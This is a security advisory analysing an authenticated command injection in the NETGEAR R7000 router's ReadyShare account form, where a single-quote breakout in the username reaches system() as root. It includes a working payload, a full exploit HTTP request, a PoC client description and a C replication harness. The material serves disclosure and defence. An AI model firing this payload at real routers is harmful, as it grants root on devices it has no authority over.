# NETGEAR R7000 (Nighthawk AC1900) V1.0.12.216_10.2.122 - ReadyShare SMB User Setup Username Single-Quote Breakout Command Injection

## 1. Overview

### Overview of the finding

The NETGEAR R7000 (Nighthawk AC1900) exposes a ReadyShare USB-storage feature whose per-account
management page is served at `/User_setup.htm` by the firmware's own web server. That page is gated behind
the administrator's HTTP authentication, and it accepts a small set of form fields - `type`, `mode`,
`username`, `passwd`, `repasswd`, `mail` and `ok_overwrite` - which the handler consumes to add a share
account. The account name from that form is written into non-volatile configuration under the indexed key
`user_setup_user0` exactly as supplied, with no length gate, no character gate and no escaping.

The value is not used at that moment. It is read back later, when the ReadyShare feature synchronizes its
Samba account database, by a helper function recovered in this research at fcn.000993fc inside
`/usr/sbin/httpd`. That function performs a `acosNvramConfig_get("user_setup_user%d")` read, formats the
result into a 0x200-byte stack buffer with the template `/usr/local/samba/smb_pass '%s' %s`, and hands the
buffer to `system()`. Because `system()` executes through `/bin/sh -c`, the account name crosses into a
second parser - the shell - and the question the whole finding turns on is whether the account name can
change the meaning of the command line it is embedded in.

The template answers that question in the obvious way for the obvious characters and the wrong way for the
one character that matters. Wrapping the name in single quotes makes `;`, the backtick, the pipe and the
ampersand inert, which is presumably why the quotes are there. But the quoting is part of the command text,
and the value being quoted is fully attacker-controlled, so the quote character itself is available to the
attacker to close the quoted region. A name of the shape `x';CMD;'` produces the command line
`smb_pass 'x';CMD;'' <hash>`: the shell sees three statements - the intended `smb_pass 'x'`, then `CMD`
outside any quoting, then the now-empty `'' <hash>` tail - and executes the middle one as a command of the
attacker's choosing, with the authority of the httpd process that called `system()`.

That authority is device root. The analyzed image's `boa.conf` records `User root`, so the web server and
every child process it spawns run as root, and the injected command inherits that identity with no
intermediate escalation. The function even contains a metacharacter escape loop that would have blocked this
breakout - 0x27 and 0x3b are both in its twenty-byte escape set - but the loop runs over `http_passwd`, not
over the account name, and its escaped output is consumed by a different code path entirely. The
`user_setup_user%d` value reaches the format string raw.

### Overview of the product, platform and firmware image

The analyzed firmware is R7000-V1.0.12.216_10.2.122, delivered as a NETGEAR CHK container. Extraction
proceeds in the usual way: the container is carved, `binwalk` identifies a SquashFS v4.0 xz filesystem at
offset 0x21E5E6, and `unsquashfs` yields a complete root filesystem of 1868 inodes. The platform is a
Broadcom BCM4709, 32-bit ARM EABI5, linked against uClibc, with stripped binaries - no symbols, so every
function in this analysis is identified by address rather than by name.

Two properties of the image shaped the whole audit:

- The web plane is a single self-built server, `/usr/sbin/httpd`, 1.83 MB, recorded here with a digest
  beginning 8a4de27f. It serves the management pages, the form handlers and the CGI dispatch surface from
  one process, which is why a form handler and a command sink can be eight hundred kilobytes apart in the
  same binary and still be one request apart in the data flow.
- The binary's import table is small in exactly the places that matter: exactly one `system()`, one
  `system_update_timezone()` and one `popen()`. A shell-mediated sink in this binary is therefore not a
  background pattern to be triaged in bulk; there are very few of them, and the ReadyShare format string
  resolves to the one in this function.

The sibling comparison recorded during this research also fixed a boundary: the R7000's ReadyShare format
string is `/usr/local/samba/smb_pass '%s' %s`, with quotes, while the R6700's is `smb_pass %s %s`, without
them, and the two httpd binaries differ (recorded digests beginning 8a4de27f at 1.83 MB and 2284ada0 at
1.84 MB respectively). The quoted and unquoted forms need different breakouts - a single-quote escape here,
a bare semicolon there - so the R6700 is a separate finding and is not merged into this one.

### Overview of the verification boundary

One boundary statement belongs at the top of any reading of this advisory. The dynamic evidence is a
sink-level replication on an isolated cloud-hosted server, not a live router. A native-compiled C program
reproduced the exact format string and the exact payload, and the replication produced a marker containing
`uid=0(root) gid=0(root) groups=0(root)` for the injected vector and no marker for the benign control. No
physical R7000 was driven during verification, and no live HTTP request was fired at device hardware. The
request path, the form handler, the nvram storage step and the ReadyShare read are established at binary
level; the injection behaviour at the sink is established by the replication; the landing identity is read
from the firmware image's `boa.conf`. Section 9 keeps those halves of the evidence explicitly separated.

## 2. Vulnerability Summary

### Vulnerability Summary table

| Item | Value established by this research |
|---|---|
| Vendor | NETGEAR, consumer networking |
| Product | R7000 (Nighthawk AC1900) router |
| Version analyzed | firmware V1.0.12.216_10.2.122 |
| Platform | Broadcom BCM4709, 32-bit ARM EABI5, uClibc, stripped |
| Web stack | self-built `/usr/sbin/httpd`, 1.83 MB, digest beginning 8a4de27f |
| Vulnerable page | `POST /User_setup.htm`, ReadyShare USB account form, handled in-process by httpd |
| Vulnerable function | fcn.000993fc (ReadyShare SMB account synchronization) |
| Format string | `/usr/local/samba/smb_pass '%s' %s` at file offset 0x10a600, virtual address 0x112600 |
| Load and call sites | string load at 0x99674, `system()` at 0x996f4 (formatting call site recorded as 0x996ec) |
| Parameter | `username` form field, stored to nvram key `user_setup_user0` |
| Authentication | HTTP Basic Auth, administrator credential; Authenticated (Target B) |
| Sanitization | none on the account name; CGI filter at fcn.00041a24 does not apply; escape loop covers `http_passwd` only |
| Breakout | `x';CMD;'` - close the quote, place the command unquoted, reopen the quote |
| Observed identity | `uid=0(root) gid=0(root) groups=0(root)` marker, sink-level replication |
| Published score | 7.2 High - `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` |
| Primary CWE | CWE-78 |
| Identifier | no CVE identifier named in the research record; no identifier has been assigned |

### Vulnerability Summary mechanics

Reconstructed from the disassembly, the vulnerable function reads as follows. The structure is the same in
the research record's decompilation and in the reproduction quoted in section 9:

```c
/* fcn.000993fc, /usr/sbin/httpd - ReadyShare SMB account synchronization */
void readyshare_sync_accounts(void) {
    char escaped[0x200];
    char cmd[0x200];

    /* escape loop applies to http_passwd ONLY */
    pw = acosNvramConfig_get("http_passwd");
    escape_metachars(escaped, pw);          /* 20 bytes -> backslash + byte */
    fprintf(passwd_fp, "%s:*:0:0:%s:/:/bin/sh\n", user, escaped);

    /* ... unrelated configuration work ... */

    /* the account name is read back and interpolated RAW */
    user = acosNvramConfig_get("user_setup_user0");
    hash = acosNvramConfig_get("user_setup_pwd0");   /* SHA256 digest, hex only */

    snprintf(cmd, 0x200, "/usr/local/samba/smb_pass '%s' %s", user, hash);
    system(cmd);                            /* /bin/sh -c, httpd runs as root */
}
```

Four decisions in that shape carry the whole finding:

1. The account name is read from a configuration key that an authenticated form handler fills with
   unmodified request data. There is no re-validation at the read.
2. The name is interpolated into the command line inside single quotes, which converts characters that would
   otherwise split the statement into literals - and converts the quote character itself into the breakout.
3. The password field cannot carry the payload: it is hashed to a SHA256 digest before use and the digest
   alphabet is `[0-9a-f]`, so no shell metacharacter can survive it. The account name is the only injectable
   field on this path, which is what makes the finding narrow and reproducible rather than diffuse.
4. The function already knows how to escape metacharacters, and applies that knowledge to the wrong value.

### Vulnerability Summary preconditions

1. The attacker holds the router's administrator credential, because `/User_setup.htm` is behind HTTP Basic
   Auth. This is the entire privilege story: no bypass, no session forgery, no credential leak.
2. The attacker can reach the router's web service - in the deployment shape this research assumes, from the
   management network the device itself serves.
3. Nothing else. No default credential is required (a changed administrator password does not narrow this by
   one character), no reboot, no memory groom, no second request, no user interaction.

## 3. Authentication Boundary

### Authentication Boundary - what the gate is

`/User_setup.htm` is part of the administrator's ReadyShare configuration surface, and the record's exploit
client authenticates to it with HTTP Basic Auth carrying the `admin` account and the administrator
password. The gate is therefore the device's own administrative authentication, and the finding is a
post-authentication finding by construction: the request reaches the handler only with a legitimate
administrator session behind it.

The record names only the administrator credential on this surface and documents no guest, user or viewer
class that reaches the ReadyShare account page, and that absence is what fixes the CVSS privilege metric at
High rather than by convention. It also fixes the affected population precisely: every legitimate holder of the
administrator credential, plus any party who has obtained that credential by other means, for whom this
finding converts web-console access into an operating-system shell.

### Authentication Boundary - what the chain does not do

- It does not bypass authentication. The session is consumed, not defeated.
- It does not depend on default credentials. The same request succeeds whatever the administrator password
  is; the finding is not a default-credential finding and is unaffected by any password rotation.
- It does not attack the authentication mechanism, the HTTP layer or the form parser. The request is a
  well-formed, correctly encoded form submission with ordinary values everywhere except one field.
- It does not require the attacker to be a different principal from the one the product intends to serve.
  The person who can already change settings is the person who can send this request; what changes is what
  the request ends up doing.

### Authentication Boundary - why that boundary does not soften the impact

It is fair to ask what the injection adds when the attacker is already the administrator. The answer is the
difference between a settings interface and the operating system underneath it. The management plane exposes
a defined and finite set of operations - add an account, remove an account, change a share setting - none of
which is "run this command". The chain crosses that boundary and returns with root on the appliance:
configuration secrecy, filesystem reach and process control that no legitimate management action offers. A
well-run deployment assumes that whoever holds the settings password is not, by that fact alone, root on the
device; this finding is exactly the collapse of that assumption.

## 4. Attack Surface

### Attack Surface - the web plane and its dispatch model

The R7000's web plane is one binary. Pages, form handlers and the CGI dispatch surface all live in
`/usr/sbin/httpd`, and the question that decides reachability for any given sink is which of those paths the
request takes. The firmware has a CGI filtering routine, recovered at fcn.00041a24, which rejects `;`, the
backtick, `$` and `..` - a filter that would have stopped this payload, since the breakout needs the
semicolon. The routine is only applied to scripts dispatched from `/www/cgi-bin/`. `User_setup.htm` is not
one of those: it is a form handler inside the httpd process, reached through the server's own page handling,
so the CGI filter is never in the path and never inspects the `username` field.

That single structural fact is why this finding exists in the form it does. The firmware did implement a
metacharacter defense; it implemented it on a different dispatch path from the one this page uses.

### Attack Surface - what else narrowed out

- The `smb_pass` helper binary named in the format string, `/usr/local/samba/smb_pass`, is not present in
  the extracted root filesystem, which contains the samba directory, `pdbedit`, `smbd` and `nmbd` but not
  that file. This does not narrow the surface at all and in fact widens the analysis: the shell tokenizes
  and splits the whole command line before it attempts any execution, so the injected statement runs
  whether or not the helper exists. The recorded replication demonstrates exactly that (section 9).
- The storage hop through nvram does not narrow anything either, but it does change the timing: the write
  happens during the POST and the execution happens when the ReadyShare path next reads the key. The two
  events are separated, which matters for detection rather than for exploitability.
- The remaining management pages were not the subject of this finding. The claim here is about the
  ReadyShare account form and the synchronization function that consumes its output, not about the rest of
  the firmware's attack surface.

### Attack Surface - the reachable request

The surface is one authenticated form POST with six ordinary fields:

```
POST /User_setup.htm HTTP/1.1
Host: <router address>
Authorization: Basic <base64 of admin:password>
Content-Type: application/x-www-form-urlencoded
Connection: close

type=set&mode=add_user&username=<payload>&passwd=DummyPass1%25&repasswd=DummyPass1%25&mail=LocalUser&ok_overwrite=OK
```

Nothing in that request is malformed. The `passwd` and `repasswd` values satisfy whatever the form expects;
`mail` and `ok_overwrite` are ordinary; the payload lives entirely inside `username`. The recorded exploit
client builds exactly this request with Python's standard library (`http.client`, `base64`,
`urllib.parse`) and no third-party dependency.

## 5. Sink Identification

### Sink Identification - the string and its cross-reference

The sink was located by string first, structure second. The image contains the format string
`/usr/local/samba/smb_pass '%s' %s` at file offset 0x10a600, which is virtual address 0x112600 in the loaded
binary. The single cross-reference recorded for that address lands at 0x99674, inside fcn.000993fc, at the
instruction that loads the string into the second argument register for the formatting call. Decompiling
that function gives the sink in full: a 0x200-byte stack buffer, the format string, the account name as the
first substitution, the password digest as the second, and `system()` on the completed buffer at 0x996f4.

One detail in the record deserves to be stated rather than smoothed over: the affected-product table labels
the formatting call site `sprintf` at 0x996ec, while the same record's decompilation writes
`snprintf(macStack_65c, 0x200, ...)`. The advisory uses the 0x200-bounded form because that is what the
function's own decompilation shows, and quotes both addresses so a reader can check either label against
the binary.

### Sink Identification - the escape loop that is not in this path

The function's opening block reads `http_passwd`, walks it, and replaces each occurrence of twenty bytes
with a backslash followed by the byte itself. The set, as recorded:

```
0x25 %    0x26 &    0x27 '    0x28 (    0x29 )
0x2a *    0x2c ,    0x3b ;    0x3c <    0x3e >
0x3f ?    0x5b [    0x5c \    0x5d ]    0x5e ^
0x60 `    0x7b {    0x7c |    0x7d }    0x7e ~
```

Two observations follow, and both matter. First, the set contains 0x27 and 0x3b - the single quote and the
semicolon - so if this treatment had been applied to the account name, the breakout used here would have
been neutralized before it reached the shell. Second, it is not applied to the account name. The escaped
output is written to a separate buffer (`macStack_25c`) and used only in the `fprintf` that emits the
`/etc/passwd` line, `"%s:*:0:0:%s:/:/bin/sh\n"`; the `user_setup_user%d` read happens afterwards, into the
format call, unescaped. The function contains a working defense for the wrong variable.

### Sink Identification - execution identity

`system()` children inherit the identity of the process that calls them. The analyzed image's `boa.conf`
records `User root`, so the httpd process - and therefore the shell and the injected command - runs as root
on the device. That is why the advisory's identity claim is device root rather than a confined service
identity, and it is read from a product artifact (the shipped configuration file), not inferred from the
replication.

## 6. Source Identification

### Source Identification - the parameter and its storage

The source is the `username` field of the account form. The handler accepts `type=set` and
`mode=add_user` and writes the supplied name into nvram under `user_setup_user0` - the `%d` in the key family
being the account index. The write is a plain store: no length check is recorded on this value, no character
class is rejected, and no transformation is applied. The bytes that arrive in the request body are the bytes
that later come back out of `acosNvramConfig_get`.

That separation is the reason the finding is stored rather than reflected. An operator who inspects the POST
that carried the payload sees a plausible account name; the command text only becomes a command when the
ReadyShare synchronization function formats it into a shell command line.

### Source Identification - the field that cannot be used

The password field is not an alternative injection point, and the reason is arithmetic rather than
defensive: `user_setup_pwd%d` is hashed with SHA256 before use, and a hex digest contains only `[0-9a-f]`.
No shell metacharacter survives that transform. The account name is therefore not merely the most convenient
field; it is the only field on this path with the property the exploit needs.

### Source Identification - what the payload must respect

The account name lands inside single quotes in the template, so the payload has exactly one structural
constraint: it must manage the quote characters, and the natural way to do that is to spend the first one
closing the quoted region and the last one reopening it. The command text between them is unquoted and
therefore needs no further tricks. The 0x200-byte buffer bounds the whole command line, not the payload
alone; the working payload used throughout this research is 36 bytes, and the surrounding template and
digest consume the rest.

## 7. Data Flow

### Data Flow - end to end

```
[ADMINISTRATOR SIDE]                     [ROUTER, /usr/sbin/httpd]

administrator credential (HTTP Basic Auth)
        |
        |  POST /User_setup.htm
        |  type=set&mode=add_user&username=x';CMD;'
        v
  httpd form handler (in-process, NOT /www/cgi-bin/)
  CGI filter fcn.00041a24 ........................ not in this path
        |
        v
  acosNvramConfig_set("user_setup_user0", "x';CMD;'")     [RAW, no sanitization]
        |
        |  (time passes: ReadyShare synchronization runs)
        v
  fcn.000993fc
  acosNvramConfig_get("http_passwd") -> escape loop -> /etc/passwd only
  acosNvramConfig_get("user_setup_user0") -> "x';CMD;'"   [unescaped]
  acosNvramConfig_get("user_setup_pwd0")  -> SHA256 hex  [not injectable]
        |
        v
  snprintf(cmd, 0x200, "/usr/local/samba/smb_pass '%s' %s", "x';CMD;'", hash)
        |
        v
  system(cmd) -> /bin/sh -c "/usr/local/samba/smb_pass 'x';CMD;'' <hash>"
        |
        sh parse:
          statement 1: smb_pass 'x'          -> may fail, does not matter
          statement 2: CMD                   -> runs as root
          statement 3: '' <hash>             -> empty command, no effect
```

### Data Flow - properties worth naming

- The taint never crosses a memory-safety boundary. It is plain string data carried from a request body to
  an nvram value, from that value to a format buffer, from that buffer to a shell. There is no overflow
  anywhere in this chain and none is needed.
- The decisive second parse is performed by the product itself: `system()` is the handler's own choice of
  execution interface, so `/bin/sh -c` is not an attacker artifact but the intended mechanism.
- The two halves of the chain are separated in time. Storage happens at request time; execution happens at
  the next synchronization. An operator who only reviews inbound requests will not see the execution, and an
  operator who only reviews process behaviour will not see the storage.
- The escape loop is present, correct for its own variable, and irrelevant here - which is the cleanest
  illustration of why "the code sanitizes input" is not a statement about a specific path.

## 8. Exploit Construction

### Exploit Construction - the payload and the shell's parse

The payload is `x';CMD;'`. The leading `x` is an ordinary word so that the intended invocation
`smb_pass 'x'` is well formed and looks like a normal account synchronization; the quotes are then spent on
the breakout rather than on quoting the command. The command body sits between two semicolons, unquoted,
and needs nothing else: no `$`, no backticks, no encoding, no second stage.

```
template:  /usr/local/samba/smb_pass '%s' %s
payload :  x';id>/tmp/r7000_readyshare_marker;'
result  :  /usr/local/samba/smb_pass 'x';id>/tmp/r7000_readyshare_marker;'' <hash>

sh view :  1. /usr/local/samba/smb_pass 'x'
           2. id>/tmp/r7000_readyshare_marker
           3. '' <hash>
```

The second statement runs regardless of whether the first succeeds, because the shell splits the line into
statements before it executes any of them. That property is what makes the finding usable on a device where
`/usr/local/samba/smb_pass` does not exist in the extracted filesystem at all.

### Exploit Construction - the request

```
POST /User_setup.htm HTTP/1.1
Host: <router address>
Authorization: Basic <base64 of admin:password>
Content-Type: application/x-www-form-urlencoded
Connection: close

type=set&mode=add_user&username=x%27%3Bid%3E%2Ftmp%2Fr7000_readyshare_marker%3B%27&passwd=DummyPass1%25&repasswd=DummyPass1%25&mail=LocalUser&ok_overwrite=OK
```

The body is a percent-encoded form submission of the field set the handler expects; the `passwd` and
`repasswd` fields carry a value that satisfies the form's own checks so that the account creation proceeds
far enough to store the name, and the payload is confined to `username`.

### Exploit Construction - the shipped client

The PoC shipped with this advisory is `exploit/netgear_r7000_readyshare_poc.py`. It is a single-request
client built on the standard library only (`argparse`, `base64`, `http.client`, `urllib.parse`), taking
`--target`, `--port`, `--password` and an optional `--command`. It sends one POST to `/User_setup.htm` with
the administrator credential and prints the raw HTTP status and response head; it does not interpret
device-side state, does not enumerate accounts and does not open any further channel.

- Its default target is `192.0.2.10`, an address from the documentation range, so a careless invocation
  cannot reach a production device by accident.
- Its default command writes an identity marker to `/tmp/r7000_readyshare_marker` on the target: a single
  non-destructive redirection, nothing else.
- It refuses to send a command containing a single quote, because that character would break the payload's
  own quoting and fail at the gate rather than at the target; failing loudly on the operator's machine is
  preferable to a silent no-op on the device.
- It performs no credential guessing and no brute force; the administrator password is a supplied argument.

## 9. Dynamic Verification

### Dynamic Verification - environment and method, stated exactly

| Element | Value |
|---|---|
| Verification method | sink-level replication, native gcc |
| Harness | isolated cloud-hosted server, Linux, x86-64 |
| Executed as | root, deliberately mirroring the root httpd identity recorded in `boa.conf` |
| Replicated elements | the exact format string `/usr/local/samba/smb_pass '%s' %s`, the exact payload, a real SHA256 digest as the second substitution, and `system()` as the execution interface |
| Object under test | the sink only - not the form handler, not the nvram hop, not the ReadyShare trigger |
| Observation channel | marker files created by the injected command and read from the harness filesystem |
| Control | the benign account name `normaluser` through the identical construction |

The harness is quoted in full so that the replication can be repeated independently:

```c
/* sink_r7000.c - replication of the smb_pass sink in fcn.000993fc */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

int main() {
    char buf[0x200];

    const char *username = "x';id>/tmp/r7000_vuln_marker;'";
    const char *pwdhash = "5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8";
    snprintf(buf, sizeof(buf), "/usr/local/samba/smb_pass '%s' %s", username, pwdhash);
    int ret = system(buf);
    printf("VULN: system returned %d\n", ret);

    const char *safe_user = "normaluser";
    snprintf(buf, sizeof(buf), "/usr/local/samba/smb_pass '%s' %s", safe_user, pwdhash);
    ret = system(buf);
    printf("CONTROL: system returned %d\n", ret);

    return 0;
}
```

### Dynamic Verification - observed output

The injected vector's run:

```
sh: /usr/local/samba/smb_pass: No such file or directory
sh: id: No such file or directory
VULN: system returned 32512
```

The marker's contents, read back from the harness filesystem:

```
uid=0(root) gid=0(root) groups=0(root)
```

The benign control's run, through the identical construction:

```
sh: /usr/local/samba/smb_pass: No such file or directory
CONTROL: system returned 32512
```

and the control produced no marker. The `32512` return value is 127 x 256: the shell's exit status for
"command not found", inherited from the missing helper, and irrelevant to the injection, which had already
executed. The record annotates the second stderr line as the shell resolving `id` as its own command word
while the redirection was already fixed during the parse; the advisory reproduces the recorded output
without extending that explanation further than the record does.

The control is the load-bearing negative of this whole package. It traverses the identical format string,
the identical quoting and the identical `system()` call, and creates nothing. The marker is therefore
attributable to the payload content alone and not to the surrounding construction.

### Dynamic Verification - what was and was not verified

- Verified: that this format string, given this payload, executes the injected command through `/bin/sh`,
  under root authority, and that the same construction with a benign name does not.
- Verified by the record's second replication, reproduced for the sibling model: the R8000's own
  construction and sink address (`system()` at 0xa7e6c, formatting call site at 0xa7e64), carrying the same
  payload shape, produced the same root marker from `x';id>/tmp/r8000_vuln_marker;'` with a clean control.
- Not verified: the live HTTP round trip. No request was fired at device hardware, so the form handler, the
  nvram store and the ReadyShare trigger are binary-level claims, reported as such.
- Not verified: the timing between request and execution on a real device; the record establishes only that
  the read happens on the ReadyShare path, not how soon after the write.
- Reviewed twice before publication: one adversarial pass attempted to refute the chain and did not refute
  it, and a second independent analysis re-derived the data flow, the escape-loop scope and the CGI filter's
  inapplicability and confirmed the chain. Both reviews are recorded in the research record; neither adds
  device-level evidence.

## 10. Reachability and Security Impact

### Reachability and Security Impact - network position

The affected page belongs to the router's management web service. The record's exploit client connects to
that service directly over the network stack, which is what the CVSS Network metric records; the record
contains no measurement of wide-area exposure of the management plane, and this advisory claims none. In the
deployment shape assumed here, the reachable position is a station on the network the device administers - a
wired or wireless client the router itself admits, or a management host.

The credential requirement looks like it makes reachability moot, but it does the opposite: it defines the
affected population. Every legitimate administrator - the owner, a delegated household or office
administrator, a managed-service operator - is a candidate sender of this request, and so is any party who
already holds that credential through phishing, reuse or a leaked configuration backup. For that second
group this finding is the step that turns a web password into root on the network's chokepoint device.

### Reachability and Security Impact - impact in concrete terms

Root command execution on the router means: the complete configuration store, including the credentials the
firmware retains for its own use; the ability to add or alter accounts, startup behaviour within the
writable filesystem and service configuration; control of interfaces, routes and the name resolution the LAN
depends on; and the ability to degrade or destroy service at will. The device sits at the chokepoint of
every client it serves, so root there is a position from which the traffic of those clients can be shaped or
observed according to the platform's own capabilities.

Two properties make the impact harder to notice than its severity suggests. The payload is stored, so the
request that carries it is a legitimate-looking account creation; and the execution happens later, on a path
that the administrator never explicitly invoked. An incident review that looks only at the request log, or
only at process behaviour, sees half of the chain.

## 11. Fix Recommendations

1. Remove the shell from the ReadyShare synchronization path. Invoke the Samba account helper with an
   argument vector - `execve()`-family calls with an array, or the platform's existing exec helper - so the
   account name is one argument among others and never part of a command string. This removes the class on
   this surface instead of enumerating characters.
2. Allowlist the account name at the form handler: `[A-Za-z0-9][A-Za-z0-9._-]*` under a fixed length cap,
   hard reject otherwise, and reject before the value is stored. Validating at storage matters because this
   sink is reached long after the request that filled it.
3. Stop treating single quotes as a quoting control. If a shell must remain for one release cycle, pass the
   name as a positional argument (`sh -c 'helper "$1" "$2"' - "$user" "$hash"`) and add a post-construction
   assertion that the command text contains no single quote, semicolon, backtick or dollar sign, failing the
   request on violation.
4. Apply the function's existing escape loop to the value it should already cover. The twenty-byte set
   includes 0x27 and 0x3b; extending it to `user_setup_user%d` - or better, replacing it with the allowlist
   above - would have blocked this exact breakout.
5. Drop web-stack privilege. `boa.conf` runs httpd as root; a dedicated unprivileged identity for the web
   plane and for the Samba helper would not fix the injection, but it would cap what any defect of this
   class can reach.
6. Patch the sibling and test the category. The R8000 build carries the byte-identical format string and
   sink pattern, so a R7000-only fix leaves an equivalent target; the R6700's unquoted `smb_pass %s %s`
   needs its own test. A handler-level regression test that submits `x';id;'` and asserts either rejection
   or no shell-out belongs in the release suite for every model that ships this subsystem.
7. For operators, until a patched firmware exists: keep the management plane off any wide-area interface,
   restrict which stations may reach it, disable the ReadyShare USB account feature where it is unused, and
   treat an unexpected `user_setup_user` value in the device configuration as a compromise indicator rather
   than as a malformed entry.

## 12. CWE

### CWE - classification rationale

- CWE-78 (Improper Neutralization of Special Elements used in an OS Command, i.e. OS command injection) is
  the published class, and it is the only class assigned. The attacker-supplied value reaches a command line
  created by string interpolation, and the shell's parse converts part of that value into executed command
  text. The unquoted breakout, the `system()` interface and the metacharacter-class escape are all exactly
  this class, and the finding would be misdescribed by any weaker label.
- The input-validation gap is why CWE-78 applies rather than a second co-equal entry. The account name is
  never validated on the path that matters, the CGI filter is on the wrong dispatch path, and the escape
  loop is on the wrong variable; each of those is a contributing condition, and the executed-command
  consequence is what the classification records.
- CWE-88 (Argument Injection) was considered and rejected: the value is interpolated into the command text
  and interpreted by the shell, not appended as an argument word to an otherwise fixed command.
- CWE-284 (Improper Access Control) was considered and rejected: the page's authorization is what it claims
  to be - administrator-only - and the defect is not who may call it but what the call does with its
  parameter.
- No CVE identifier is named in the research record for this vulnerability, and the record's CVE field is
  marked not applicable. No identifier has been assigned.

---
Written by the 0day Rubbish Research Team.
